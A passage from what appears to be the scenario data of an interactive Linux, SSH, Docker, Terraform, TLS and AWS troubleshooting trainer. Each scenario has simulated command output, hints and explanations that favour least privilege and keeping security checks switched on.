 why:'Two services cannot listen on the same port. nginx -t passes because the config is fine; the problem is the port, which only the log and ss reveal. Always read the service log first. Then decide which program should own the port, and disable the other so it does not come back after the next reboot.'},
{id:'ssh',name:'SSH key refused (server side)',tag:'SSH',sym:'You added your public key to the server, but ssh still asks for a password or says Permission denied (publickey). Fix it on the server.',
 cmds:[
 [/^ssh -v alice@server( -i \S+)?$/,'debug1: Offering public key: /home/me/.ssh/id_ed25519\ndebug1: Authentications that can continue: publickey,password\nalice@server: Permission denied (publickey).'],
 [/^(tail|cat|grep.*) \/var\/log\/auth\.log.*$|^journalctl -u ssh.*$/,'sshd[2210]: Authentication refused: bad ownership or modes for directory /home/alice/.ssh'],
 [/^ls -ld ~\/\.ssh$|^ls -ld \/home\/alice\/\.ssh$/,'drwxrwxrwx 2 alice alice 4096 Nov 18 08:40 /home/alice/.ssh'],
 [/^ls -l ~\/\.ssh( \/authorized_keys)?$|^ls -la ~\/\.ssh$/,'-rw-rw-rw- 1 alice alice  101 Nov 18 08:40 authorized_keys'],
 [/^sshd -T \| grep -i strictmodes$/,'strictmodes yes']],
 fix:[[/^chmod 700 (~|\/home\/alice)\/\.ssh$/,'mode of .ssh changed to 0700 (drwx------)'],
      [/^chmod 600 (~|\/home\/alice)\/\.ssh\/authorized_keys$/,'mode of authorized_keys changed to 0600 (-rw-------)']],
 hints:['The server log (auth.log) tells you why a key was refused. Client output only says Permission denied.','The log says bad ownership or modes. sshd refuses keys if the folder is writable by others (StrictModes).','Run chmod 700 ~/.ssh and chmod 600 ~/.ssh/authorized_keys.'],
 why:'With StrictModes on (the default), sshd ignores authorized_keys if the file or the .ssh folder can be changed by anyone but the owner, because another user could add their own key. Correct modes: 700 for ~/.ssh and 600 for authorized_keys. Never "fix" this by turning StrictModes off.'},
{id:'ci',name:'CI pipeline fails',tag:'CI/CD',sym:'Every push fails the CI build at "npm ci", but it works on your laptop. Find out why and fix it.',
 cmds:[
 [/^cat \.github\/workflows\/ci\.ya?ml$/,'steps:\n  - uses: actions/checkout@v6\n  - uses: actions/setup-node@v6\n    with: { node-version: 24 }\n  - run: npm ci\n  - run: npm test'],
 [/^npm ci$/,'npm error `npm ci` can only install packages when your package.json and package-lock.json are in sync.\nnpm error Missing: express@4.21.2 from lock file'],
 [/^git status( -s)?$/,' M package.json\n(package-lock.json is not changed)'],
 [/^git diff( package\.json)?$/,'+    "express": "^4.21.2",'],
 [/^cat package-lock\.json$/,'(lock file does not list express 4.21.2)']],
 fix:[[/^npm install$/,'added 1 package, updated package-lock.json'],
      [/^git add package\.json package-lock\.json$|^git add -A$|^git add \.$/,'staged'],
      [/^git commit( -am?| -m)? ?.*$/,'[main 3f2a9c1] Add express and update lock file']],
 hints:['Read the CI error: npm ci insists that package.json and package-lock.json match.','git status shows you changed package.json but not package-lock.json.','Run npm install to update the lock file, then commit both files.'],
 why:'npm ci installs exactly what the lock file says and fails if it disagrees with package.json. That is on purpose: builds must be reproducible. The fix is to commit the lock file together with package.json, never to switch CI to npm install.'},
{id:'db',name:'App cannot reach the database',tag:'Docker',sym:'With Docker Compose the app container starts, then crashes with a database connection error. Postgres is running fine. Fix the app config.',
 cmds:[
 [/^docker compose ps$|^docker ps( -a)?$/,'NAME      STATUS                     PORTS\ndb        Up 5 minutes (healthy)     5432/tcp\napp       Restarting (1) 10 seconds ago'],
 [/^docker compose logs app$|^docker logs app$/,'Error: connect ECONNREFUSED 127.0.0.1:5432\n    at TCPConnectWrap.afterConnect'],
 [/^cat compose\.ya?ml$|^cat docker-compose\.ya?ml$/,'services:\n  app:\n    build: .\n    environment:\n      DATABASE_URL: postgres://user:pw@localhost:5432/shop\n  db:\n    image: postgres:17'],
 [/^docker compose exec db pg_isready$/,'/var/run/postgresql:5432 - accepting connections']],
 fix:[[/^sed -i .*s\/localhost\/db\/.*compose\.ya?ml$|^sed -i .*localhost.*db.*compose\.ya?ml$|^nano compose\.ya?ml$|^vim? compose\.ya?ml$/,'DATABASE_URL changed to postgres://user:pw@db:5432/shop'],
      [/^docker compose up -d( --build)?$|^docker compose restart app$/,'app Started. Status: Up (healthy)']],
 hints:['The log says ECONNREFUSED 127.0.0.1:5432. 127.0.0.1 is where the app is looking.','Inside a container, localhost means that container itself, not the db container.','Use the service name as the host: change localhost to db in DATABASE_URL (edit compose.yaml, for example with sed -i "s/localhost/db/" compose.yaml), then docker compose up -d.'],
 why:'Compose puts every service on one network where each service name is a DNS name. localhost always points at the container you are in. So use db as the host name. (Real passwords belong in secrets or an env file kept out of Git, not in compose.yaml.)'},
{id:'lock',name:'Terraform state lock',tag:'Terraform',sym:'terraform apply stops with "Error acquiring the state lock". Your teammate says nobody is running Terraform. Clear it the safe way.',
 cmds:[
 [/^terraform plan$|^terraform apply$/,'Error: Error acquiring the state lock\nLock Info:\n  ID:        6f1c2d9a-4b7e-8a31-9d52-0c8e1f7a3b10\n  Operation: OperationTypeApply\n  Who:       ci-runner@build-42\n  Created:   2026-11-18 03:12:09 UTC'],
 [/^ps aux \| grep terraform$/,'(no terraform process is running on this machine)'],
 [/^gh run list$/,'build-42  cancelled  Deploy  3 hours ago\n(the CI job that held the lock was cancelled mid-apply)'],
 [/^terraform state list$/,'aws_instance.web\naws_security_group.web\naws_s3_bucket.assets']],
 fix:[[/^terraform force-unlock 6f1c2d9a-4b7e-8a31-9d52-0c8e1f7a3b10$/,'Do you really want to force-unlock? (yes)\nTerraform state has been successfully unlocked!']],
 hints:['Read the Lock Info: who holds the lock, since when, for which operation.','First confirm nobody is really running it. The CI job build-42 was cancelled three hours ago, so the lock is stale.','Only after that: terraform force-unlock <the lock ID from the error>.'],
 why:'The lock stops two applies from corrupting state. A cancelled or crashed run can leave it behind. Force-unlock is safe only when you have proved nobody is applying. Never use it just because the error is annoying. Then run terraform plan again before apply.'},
{id:'cert',name:'Certificate expired',tag:'TLS',sym:'Browsers show "Your connection is not private" for shop.example.com. The site was fine yesterday. Renew it and make sure the server uses the new certificate.',
 cmds:[
 [/^curl -I https:\/\/shop\.example\.com$|^curl -vI https:\/\/shop\.example\.com$/,'curl: (60) SSL certificate problem: certificate has expired'],
 [/^openssl x509 -enddate -noout -in \/etc\/letsencrypt\/live\/shop\.example\.com\/cert\.pem$/,'notAfter=Nov 17 04:11:22 2026 GMT'],
 [/^certbot certificates$/,'Certificate Name: shop.example.com\n  Expiry Date: 2026-11-17 (INVALID: EXPIRED)'],
 [/^systemctl (status|list-timers) .*certbot.*$/,'certbot.timer: inactive (dead)  (the renewal timer was never enabled)'],
 [/^nginx -t$/,'nginx: configuration file test is successful']],
 fix:[[/^certbot renew( --force-renewal)?$/,'Renewing certificate for shop.example.com... success. New expiry: 2027-02-16'],
      [/^systemctl reload nginx$|^nginx -s reload$/,'nginx reloaded. Now serving the new certificate.']],
 hints:['The curl error says the certificate has expired. Confirm the date with openssl or certbot certificates.','Renew it with certbot. Then think: does nginx pick up the new file on its own?','certbot renew, then systemctl reload nginx. Afterwards enable the timer so it never repeats: systemctl enable --now certbot.timer.'],
 why:'A forgotten renewal is one of the most common real outages. Two steps: get the new certificate, then reload the server so it uses it. The lasting fix is automation (certbot.timer or your platform) plus an alert about 30 days before expiry.'}
,{id:'ans',name:'Ansible play fails with permission denied',tag:'Ansible',sym:'Your playbook installs nginx on the web servers, but the run stops with a permission error on the install task. The servers are reachable.',
 cmds:[
 [/^cat site\.ya?ml$/,'- hosts: web\n  tasks:\n    - name: Install nginx\n      ansible.builtin.apt:\n        name: nginx\n        state: present'],
 [/^ansible web -m ping$|^ansible all -m ping$/,'web1 | SUCCESS => {"ping": "pong"}'],
 [/^ansible-playbook site\.ya?ml --syntax-check$/,'playbook: site.yml  (syntax is fine)'],
 [/^ansible-playbook site\.ya?ml$/,'TASK [Install nginx] ******\nfatal: [web1]: FAILED! => {"msg": "E: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)"}']],
 fix:[[/^(sed -i .*become.*site\.ya?ml|nano site\.ya?ml|vim? site\.ya?ml)$/,'site.yml now has "become: true" under the play'],
      [/^ansible-playbook site\.ya?ml$/,'TASK [Install nginx] ******\nchanged: [web1]\nPLAY RECAP: web1 ok=2 changed=1 failed=0']],
 fixOrder:1,
 hints:['Run the playbook and read the failed task message.','Permission denied on a dpkg lock means the task ran as a normal user. Installing packages needs root.','Add become: true to the play (under hosts: web), then run the playbook again.'],
 why:'Ansible connects as your normal user. Tasks that change the system, like installing packages, need privilege escalation: become: true. Ping succeeding only proves the connection works, not the permissions. Put become on the play or the single task that needs it, not everywhere.'},
{id:'iam',name:'AWS AccessDenied on upload',tag:'IAM',sym:'A script using the dev-bot user fails to upload a file to the acme-reports bucket with AccessDenied. Give it exactly the access it needs and no more.',
 cmds:[
 [/^aws sts get-caller-identity$/,'{"UserId":"AIDAEXAMPLE","Account":"123456789012","Arn":"arn:aws:iam::123456789012:user/dev-bot"}'],
 [/^aws s3 cp report\.csv s3:\/\/acme-reports\/$/,'upload failed: An error occurred (AccessDenied): User arn:aws:iam::123456789012:user/dev-bot is not authorized to perform: s3:PutObject on resource: "arn:aws:s3:::acme-reports/report.csv" because no identity-based policy allows the s3:PutObject action'],
 [/^aws iam list-attached-user-policies --user-name dev-bot$/,'AttachedPolicies: AmazonS3ReadOnlyAccess'],
 [/^aws iam list-user-policies --user-name dev-bot$/,'PolicyNames: []'],
 [/^aws iam attach-user-policy --user-name dev-bot --policy-arn \S*AmazonS3FullAccess$/,'That would work, but dev-bot could then delete every bucket in the account. Too much. Write a policy for one action on one bucket instead.']],
 fix:[[/^aws iam put-user-policy --user-name dev-bot --policy-name \S+ --policy-document file:\/\/\S+\.json$/,'Policy attached (s3:PutObject on arn:aws:s3:::acme-reports/*)\nupload: ./report.csv to s3://acme-reports/report.csv']],
 hints:['The error names the user, the action and the resource. Read all three.','dev-bot has only read access. It needs s3:PutObject on the acme-reports bucket.','Do not attach AmazonS3FullAccess. Save a small JSON policy and run aws iam put-user-policy --user-name dev-bot --policy-name reports-write --policy-document file://reports-write.json'],
 why:'AccessDenied messages tell you the exact action and resource that is missing. Least privilege means granting only that: s3:PutObject on arn:aws:s3:::acme-reports/*. Broad managed policies make the error go away but leave a large blast radius if the key leaks. Better still: use a role with short-lived credentials instead of a long-lived user key.'},
{id:'bad502',name:'502 Bad Gateway',tag:'Linux',sym:'The site returns 502 Bad Gateway. nginx is up, but the app behind it is not answering. Find out why and get it running.',
 cmds:[
 [/^curl -I http:\/\/localhost$/,'HTTP/1.1 502 Bad Gateway\nServer: nginx'],
 [/^tail( -n? ?\d+)? \/var\/log\/nginx\/error\.log$|^cat \/var\/log\/nginx\/error\.log$/,'connect() failed (111: Connection refused) while connecting to upstream, upstream: "http://127.0.0.1:3000/"'],
 [/^systemctl status app$/,'● app.service\n   Active: failed (Result: exit-code) since 3 minutes ago'],
 [/^(journalctl -u app( -n \d+)?( --no-pager)?|journalctl -xeu app)$/,'app[1204]: Error: DATABASE_URL is not set\napp[1204]: process exited with code 1'],
 [/^ss -tlnp$/,'LISTEN 0 511 0.0.0.0:80 users:(("nginx",pid=801))\n(nothing is listening on port 3000)'],
 [/^cat \/etc\/app\.env$/,'PORT=3000\n(no DATABASE_URL line)']],
 fix:[[/^(echo .*DATABASE_URL=.* >> \/etc\/app\.env|nano \/etc\/app\.env|vim? \/etc\/app\.env)$/,'/etc/app.env now has DATABASE_URL'],
      [/^systemctl restart app$|^systemctl start app$/,'app started. Active: active (running), listening on :3000\n(curl -I http://localhost now returns 200)']],
 hints:['502 means nginx is fine but its upstream failed. The nginx error log names the upstream.','Connection refused on 127.0.0.1:3000 means the app is not running. Ask why: systemctl status app, then journalctl -u app.','The app exits because DATABASE_URL is not set. Add it to /etc/app.env, then systemctl restart app.'],
 why:'A 502 is the proxy telling you the backend did not give a valid answer. Work from the edge inward: proxy log, then the app service, then the app log. Keep real secrets like database passwords in a protected env file or a secret manager, with tight permissions, never typed on a shared shell where history can store them.'}
,{id:'sshhost',name:'Remote host identification has changed',tag:'SSH',sym:'ssh to a server you use often now stops with a big warning, "REMOTE HOST IDENTIFICATION HAS CHANGED", and refuses to connect.',
 cmds:[
 [/^ssh alice@server$/,'@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nOffending ED25519 key in /home/me/.ssh/known_hosts:7\nHost key verification failed.'],
 [/^ssh-keygen -F server$/,'# Host server found: line 7\nserver ssh-ed25519 AAAAC3Nza...'],
 [/^cat ticket\.txt$/,'Ticket 482: server was reinstalled on Nov 22.\nNew host key fingerprint (from the console, published on the wiki):\nSHA256:k3Fq9xV0aLw2n7Zt1uP8yQe4RbS6mHdJ5cN0oXvTgIA'],
 [/^ssh-keygen -lf \/etc\/ssh\/ssh_host_ed25519_key\.pub$/,'256 SHA256:k3Fq9xV0aLw2n7Zt1uP8yQe4RbS6mHdJ5cN0oXvTgIA root@server (ED25519)'],
 [/^ssh -o StrictHostKeyChecking=no alice@server$/,'That connects, but it turns off the very check that protects you. Do not do this. Verify the fingerprint instead.']],
 fix:[[/^ssh-keygen -R server$/,'Host server found: line 7\n/home/me/.ssh/known_hosts updated.'],
      [/^ssh alice@server$/,'The authenticity of host \'server\' can\'t be established.\nED25519 key fingerprint is SHA256:k3Fq9xV0aLw2n7Zt1uP8yQe4RbS6mHdJ5cN0oXvTgIA.\nThis matches the fingerprint in ticket 482. Typed yes.\nWelcome to server.']],
 fixOrder:1,
 hints:['The warning means the key the server shows is different from the one saved in known_hosts line 7. Ask why before you do anything.','Read ticket.txt: the server was reinstalled, so a new host key is expected. Compare its fingerprint with the one published.','Remove the old entry with ssh-keygen -R server, then connect again and check the fingerprint it shows against the ticket before you answer yes.'],
 why:'Host keys prove you are talking to the real server. A changed key has two possible causes: a harmless rebuild, or a man-in-the-middle attack. Never just delete the entry. First confirm the new fingerprint through another trusted route (console, ticket, wiki). Then remove the old line and accept the new key. Turning off StrictHostKeyChecking removes the protection for good.'},
{id:'sshrefused',name:'ssh: Connection refused',tag:'SSH',sym:'ssh alice@server says "Connection refused". The server answers ping. You are on the VM console, since SSH itself is down.',
 cmds:[
 [/^ssh alice@server$/,'ssh: connect to host server port 22: Connection refused'],
 [/^ping -c ?\d+ server$|^ping server$/,'64 bytes from server: icmp_seq=1 ttl=64 time=0.4 ms (the host is up)'],
 [/^(ss|netstat) -(tlnp|tulpn|ltnp|plnt|tlpn)( \| grep :?22)?$/,'(nothing is listening on port 22)'],
 [/^systemctl status ssh(d)?$/,'● ssh.service - OpenBSD Secure Shell server\n   Loaded: loaded (disabled)\n   Active: inactive (dead)'],
 [/^ufw status$/,'Status: inactive'],
 [/^nc -zv server 22$/,'nc: connect to server port 22 (tcp) failed: Connection refused']],
 fix:[[/^systemctl (enable --now|start) ssh(d)?$/,'ssh started. Active: active (running), listening on 0.0.0.0:22\n(ssh alice@server now connects)']],
 hints:['Refused is not the same as timed out. Refused means the host answered but nothing accepts connections on that port (or a firewall rejects).','ss -tlnp shows nothing on port 22, and systemctl status ssh shows it is not running.','Start it and make it start at boot: systemctl enable --now ssh (the service is called sshd on RHEL).'],
 why:'Connection refused: the machine is reachable, but no program listens on the port. Check the service first (systemctl status, ss -tlnp). Use enable --now so it also survives a reboot. This is why cloud servers need a console as a way back in when SSH breaks.'},
{id:'sshtimeout',name:'ssh: Connection timed out',tag:'SSH',sym:'ssh alice@server hangs and ends with "Connection timed out". The VM is running. You are on the VM console.',
 cmds:[
 [/^ssh alice@server$/,'ssh: connect to host server port 22: Connection timed out'],
 [/^nc -zv -w ?\d+ server 22$/,'nc: connect to server port 22 (tcp) timed out: Operation now in progress'],
 [/^(ss|netstat) -(tlnp|tulpn|ltnp|plnt|tlpn)( \| grep :?22)?$/,'LISTEN 0 128 0.0.0.0:22 users:(("sshd",pid=612))\n(sshd is running and listening)'],
 [/^systemctl status ssh(d)?$/,'Active: active (running)'],
 [/^ufw status( verbose)?$/,'Status: active\nDefault: deny (incoming), allow (outgoing)\n(no rule allows port 22)'],
 [/^iptables -L -n$/,'(managed by ufw: see ufw status)']],
 fix:[[/^ufw allow (22(\/tcp)?|ssh|OpenSSH)$/,'Rule added\n(ssh alice@server now connects)']],
 hints:['Timed out means packets are being silently dropped, usually by a firewall, not refused by the server.','sshd is running and listening, so the service is fine. Check the firewall on the host: ufw status.','The default is deny incoming and no rule allows port 22. Add it: ufw allow 22/tcp.'],
 why:'Timeout = silent drop (firewall or security group). Refused = reachable but no listener. Check both layers: the host firewall (ufw, firewalld) and, in the cloud, the security group or network ACL. Always add the SSH rule before enabling a firewall on a remote machine, or you lock yourself out.'},
{id:'sshkeyperm',name:'Private key permissions too open',tag:'SSH',sym:'Key-based login fails on your laptop with "UNPROTECTED PRIVATE KEY FILE" and then falls back to Permission denied. The server is fine.',
 cmds:[
 [/^ssh -i ~\/\.ssh\/id_ed25519 alice@server$/,'@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@         WARNING: UNPROTECTED PRIVATE KEY FILE!          @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nPermissions 0644 for \'/home/me/.ssh/id_ed25519\' are too open.\nThis private key will be ignored.\nalice@server: Permission denied (publickey).'],
 [/^ls -l ~\/\.ssh$|^ls -la ~\/\.ssh$/,'-rw-r--r-- 1 me me 411 id_ed25519\n-rw-r--r-- 1 me me  98 id_ed25519.pub'],
 [/^ls -ld ~\/\.ssh$/,'drwx------ 2 me me 4096 /home/me/.ssh']],
 fix:[[/^chmod 600 ~\/\.ssh\/id_ed25519$/,'mode of id_ed25519 is now 0600 (-rw-------)'],
      [/^ssh -i ~\/\.ssh\/id_ed25519 alice@server$/,'Welcome to server. (logged in with the key, no password)']],
 fixOrder:1,
 hints:['The warning is printed by the ssh client on your own machine, before it even talks to the server.','Other users can read your private key (mode 644), so ssh refuses to use it.','chmod 600 ~/.ssh/id_ed25519, then try again.'],
 why:'A private key must be readable only by you (600). If others can read it, they could copy it and become you, so ssh ignores it. Client-side problem, client-side fix. The .pub file can stay 644. Compare with the server-side version of this problem, where authorized_keys or ~/.ssh had wrong modes.'},
{id:'sshmany',name:'Too many authentication failures',tag:'SSH',sym:'ssh alice@server fails with "Too many authentication failures" before you can even type a password. Your correct key is in ~/.ssh.',
 cmds:[
 [/^ssh alice@server$/,'Received disconnect from server port 22:2: Too many authentication failures\nDisconnected from server port 22'],
 [/^ssh-add -l$/,'256 SHA256:aaa... work-github (ED25519)\n256 SHA256:bbb... old-laptop (ED25519)\n3072 SHA256:ccc... aws-prod (RSA)\n256 SHA256:ddd... gitlab (ED25519)\n256 SHA256:eee... test-vm (ED25519)\n256 SHA256:fff... alice-server (ED25519)'],
 [/^ssh -v alice@server$/,'debug1: Offering public key: work-github\ndebug1: Offering public key: old-laptop\ndebug1: Offering public key: aws-prod\ndebug1: Offering public key: gitlab\ndebug1: Offering public key: test-vm\nReceived disconnect: Too many authentication failures'],
 [/^grep -i maxauthtries \/etc\/ssh\/sshd_config$/,'#MaxAuthTries 6 (default)'],
 [/^ls ~\/\.ssh$/,'id_ed25519_server  id_ed25519_server.pub  known_hosts  config']],
 fix:[[/^ssh -o IdentitiesOnly=yes -i ~\/\.ssh\/id_ed25519_server alice@server$|^ssh -i ~\/\.ssh\/id_ed25519_server -o IdentitiesOnly=yes alice@server$/,'debug1: Offering public key: id_ed25519_server\nAuthenticated. Welcome to server.']],
 hints:['The server counts every key your client offers. After 6 failed tries it hangs up.','ssh-add -l shows six keys loaded in your agent. The right key (alice-server) is the sixth, so it is never reached.','Offer only the right key: ssh -o IdentitiesOnly=yes -i ~/.ssh/id_ed25519_server alice@server. To make it permanent, put IdentityFile and IdentitiesOnly yes in ~/.ssh/config.'],
 why:'ssh tries every key from your agent first, in order. Servers stop after MaxAuthTries (default 6) failed attempts. IdentitiesOnly yes with an explicit IdentityFile stops the agent flooding the server. Do not raise MaxAuthTries on the server, because that helps attackers guess more.'},
{id:'sshnokey',name:'Key login fails: key not installed',tag:'SSH',sym:'You generated a key pair and ssh still says Permission denied (publickey), and your keyless login to alice@server never works. Password login is still enabled on the server.',
 cmds:[
 [/^ssh alice@server$|^ssh -v alice@server$/,'debug1: Offering public key: /home/me/.ssh/id_ed25519\ndebug1: Authentications that can continue: publickey,password\nalice@server\'s password:'],
 [/^ssh-keygen -lf ~\/\.ssh\/id_ed25519\.pub$/,'256 SHA256:Qk7mP2... me@laptop (ED25519)'],
 [/^ssh alice@server cat ~\/\.ssh\/authorized_keys$/,'ssh-ed25519 AAAAC3...  alice@old-laptop\n(the key from me@laptop is not in the file)'],
 [/^ls -l ~\/\.ssh$/,'-rw------- 1 me me 411 id_ed25519\n-rw-r--r-- 1 me me  98 id_ed25519.pub']],
 fix:[[/^ssh-copy-id -i ~\/\.ssh\/id_ed25519(\.pub)? alice@server$/,'Number of key(s) added: 1\nNow try logging into the machine, with: ssh \'alice@server\''],
      [/^ssh alice@server$/,'(no password asked) Welcome to server.']],
 fixOrder:1,
 hints:['A key pair on your laptop is useless until the public half is on the server.','The server authorized_keys holds only the old laptop key, not your new one.','ssh-copy-id -i ~/.ssh/id_ed25519.pub alice@server (it asks for the password once), then ssh again.'],
 why:'Keyless login works like this: the server keeps your public key in ~/.ssh/authorized_keys and challenges your client to prove it holds the private key. ssh-copy-id appends the key with the right modes. Afterwards you can set PasswordAuthentication no on the server. Do that only after you have confirmed key login works.'},
{id:'sshroot',name:'Root login denied',tag:'SSH',sym:'ssh root@server keeps saying "Permission denied, please try again" even with the right root password.',
 cmds:[
 [/^ssh root@server$/,'root@server\'s password:\nPermission denied, please try again.'],
 [/^grep -i permitrootlogin \/etc\/ssh\/sshd_config$/,'PermitRootLogin no'],
 [/^(tail|grep).*\/var\/log\/auth\.log.*$/,'sshd[3101]: User root from 192.168.1.20 not allowed because none of user\'s groups are listed in AllowGroups\nsshd[3101]: Failed password for invalid user root'],
 [/^sed -i .*PermitRootLogin (yes|prohibit-password).*sshd_config$/,'That would let you in, but root is the most attacked account on the internet. Prefer a normal user with sudo and keep root login off.']],
 fix:[[/^ssh alice@server$/,'alice@server\'s password: ... Welcome to server.'],
      [/^-i$|^su -$|^sudo -i$/,'root@server:~#   (you now have root, and sudo logged who did it)']],
 fixOrder:1,
 hints:['This is the setting working as designed: PermitRootLogin no.','Do not turn it on. Log in as your normal user instead.','ssh alice@server, then sudo -i when you need root.'],
 why:'Disabling direct root login is a core hardening step. Every attacker tries "root" first, and a shared root account gives you no audit trail. A named user plus sudo means every admin action is logged against a person.'},
{id:'sshconf',name:'sshd will not restart after a config edit',tag:'SSH',sym:'You edited /etc/ssh/sshd_config to disable passwords. Now systemctl restart ssh fails. Your current session is still open, so do not close it.',
 cmds:[
 [/^systemctl restart ssh(d)?$/,'Job for ssh.service failed because the control process exited with error code.\nSee "systemctl status ssh.service" and "journalctl -xeu ssh.service" for details.'],
 [/^sshd -t$/,'/etc/ssh/sshd_config line 14: Bad configuration option: PasswordAuthenication\n/etc/ssh/sshd_config: terminating, 1 bad configuration options'],
 [/^grep -n -i password \/etc\/ssh\/sshd_config$/,'14:PasswordAuthenication no'],
 [/^systemctl status ssh(d)?$/,'Active: failed\nsshd: /etc/ssh/sshd_config line 14: Bad configuration option: PasswordAuthenication']],
 fix:[[/^sed -i .*PasswordAuthentication.*\/etc\/ssh\/sshd_config$|^nano \/etc\/ssh\/sshd_config$|^vim? \/etc\/ssh\/sshd_config$/,'line 14 now reads: PasswordAuthentication no'],
      [/^sshd -t$/,'(no output means the configuration is valid)'],
      [/^systemctl (restart|reload) ssh(d)?$/,'ssh restarted. Active: active (running)']],
 fixOrder:1,
 hints:['sshd -t tests the config without touching the running service. Always run it before a restart.','Line 14 has a typo: PasswordAuthenication (extra "e").','Fix the spelling, run sshd -t until it prints nothing, then restart.'],
 why:'A bad sshd_config means sshd will not come back after a restart, and if you close your session you are locked out. Safe routine: keep one session open, edit, run sshd -t, restart, then test a second new login before closing the first.'},
{id:'script',name:'Script says Permission denied',tag:'Linux',sym:'You wrote deploy.sh, but ./deploy.sh answers "Permission denied". You own the file.',
 cmds:[
 [/^\.\/deploy\.sh$/,'bash: ./deploy.sh: Permission denied'],
 [/^ls -l deploy\.sh$/,'-rw-r--r-- 1 alice alice 212 Nov 18 09:10 deploy.sh'],
 [/^bash deploy\.sh$/,'deploying... ok\n(this works, but it only avoids the real problem: the file is not executable)'],
 [/^mount \| grep -E "noexec"$/,'(no noexec mounts here)']],
 fix:[[/^chmod (\+x|u\+x|755|700) deploy\.sh$/,'mode changed to -rwxr-xr-x'],
      [/^\.\/deploy\.sh$/,'deploying... done']],
 fixOrder:1,
 hints:['ls -l shows the permission bits. Look for x.','The file is -rw-r--r--: nobody has execute permission.','chmod +x deploy.sh, then run ./deploy.sh again.'],
 why:'Running a file directly needs the execute bit. Reading it with bash deploy.sh works around that. If chmod +x does not help, check for a noexec mount option (common on /tmp) or a bad shebang line.'},
{id:'cron',name:'Cron job never runs',tag:'Linux',sym:'A backup script works when you run it by hand, but the cron job set to run every minute does nothing. No backup files appear.',
 cmds:[
 [/^crontab -l$/,'* * * * * backup.sh'],
 [/^(grep CRON \/var\/log\/syslog.*|journalctl -u cron( -n \d+)?( --no-pager)?)$/,'CRON[2201]: (alice) CMD (backup.sh)\nCRON[2200]: (alice) MAIL (mailed 1 byte of output)\n/bin/sh: 1: backup.sh: not found'],
 [/^which backup\.sh$/,'/home/alice/bin/backup.sh  (found only because your shell PATH includes ~/bin)'],
 [/^ls -l \/home\/alice\/bin\/backup\.sh$|^ls -l \/home\/alice\/backup\.sh$/,'-rwxr-xr-x 1 alice alice 340 backup.sh'],
 [/^echo \$PATH$/,'/home/alice/bin:/usr/local/bin:/usr/bin:/bin\n(cron uses only /usr/bin:/bin)']],
 fix:[[/^crontab -e$|^echo .*\/home\/alice\/bin\/backup\.sh.*\| crontab -$/,'crontab updated:\n* * * * * /home/alice/bin/backup.sh >> /home/alice/backup.log 2>&1\n(the next minute the backup file appears)']],
 hints:['Cron writes what it ran to the system log. Look there.','The log says backup.sh: not found. Cron does not use your login PATH.','Edit the job (crontab -e) and use the full path /home/alice/bin/backup.sh. Also send output to a log file.'],
 why:'Cron runs with a tiny environment and a short PATH, no profile files. Use absolute paths for the command and for anything it opens, and redirect output (>> file 2>&1) so errors are not lost. Always read the cron log before guessing.'},
{id:'load',name:'Server slow: runaway process',tag:'Linux',sym:'The server is very slow, everything lags, and the load average is high. Something is eating the CPU. Find it and stop it safely.',
 cmds:[
 [/^uptime$/,'load average: 8.21, 7.90, 6.12   (this machine has 2 CPUs)'],
 [/^top -bn1( \| head( -\d+)?)?$/,'  PID USER   %CPU %MEM COMMAND\n 4821 alice  99.8  2.1 python3\n  912 mysql   1.2  9.4 mysqld\n  801 root    0.3  0.1 nginx'],
 [/^ps aux --sort=-%cpu \| head( -\d+)?$/,'alice 4821 99.8 2.1 python3 report.py --loop'],
 [/^ps -fp 4821$/,'alice 4821 4790 python3 report.py --loop   (started by a test script and left running)'],
 [/^ls -l \/proc\/4821\/cwd$/,'/proc/4821/cwd -> /home/alice/tests']],
 fix:[[/^(kill( -(15|TERM))? 4821|pkill( -f)? report\.py|kill -(9|KILL) 4821)$/,'process 4821 ended. load average falling: 3.1, 6.8, 6.0']],
 hints:['uptime says the load is far above the number of CPUs. top or ps sorted by CPU shows who is responsible.','PID 4821, python3 report.py --loop, at 99.8% CPU. It is not a system service; it is a test script left running.','kill 4821 (the polite signal). Use kill -9 only if it ignores that.'],
 why:'kill sends SIGTERM, which lets the program clean up. kill -9 (SIGKILL) cannot be caught and gives no clean-up, so it is the last resort. Always check what the process is before killing it, and find out why it was running (here: a forgotten loop), so it does not return.'},
{id:'oom',name:'Process killed: out of memory',tag:'Linux',sym:'A Java service keeps vanishing with no error in its own log. The server has 2 GB of RAM and no swap.',
 cmds:[
 [/^(dmesg|journalctl -k)( -T)?( \| grep -i (oom|"?killed"?|"out of memory"))?$/,'Out of memory: Killed process 913 (java) total-vm:3412000kB, anon-rss:1710000kB'],
 [/^free -h$/,'              total   used   free\nMem:          1.9Gi  1.8Gi   40Mi\nSwap:            0B     0B     0B'],
 [/^swapon --show$/,'(empty: no swap configured)'],
 [/^ps aux --sort=-%mem \| head( -\d+)?$/,'alice 913 80.1 java -Xmx3g -jar app.jar\n(the heap limit is 3g on a 2g machine)']],
 fix:[[/^fallocate -l 2G \/swapfile$/,'(created /swapfile, 2G)'],
      [/^chmod 600 \/swapfile$/,'(only root can read it)'],
      [/^mkswap \/swapfile$/,'Setting up swapspace version 1, size = 2 GiB'],
      [/^swapon \/swapfile$/,'swap is on. free -h now shows Swap: 2.0Gi\n(the service stays up. Note: also lower -Xmx and add the swapfile to /etc/fstab.)']],
 fixOrder:1,
 hints:['Kernel messages record who the OOM killer picked.','dmesg shows the java process was killed for using too much memory. free -h shows no swap at all.','Create a swap file: fallocate -l 2G /swapfile, chmod 600, mkswap, swapon, in that order.'],
 why:'When RAM runs out the kernel kills a process. Swap gives a safety buffer, but it is not the cure: here the java heap (-Xmx3g) is larger than the machine, so lower it or add RAM. Swap files must be mode 600, and need an /etc/fstab line to come back after a reboot.'},
{id:'expired',name:'Your account has expired',tag:'Linux',sym:'A contractor can no longer log in: ssh says "Your account has expired; please contact your system administrator." The password is right and the account exists.',
 cmds:[
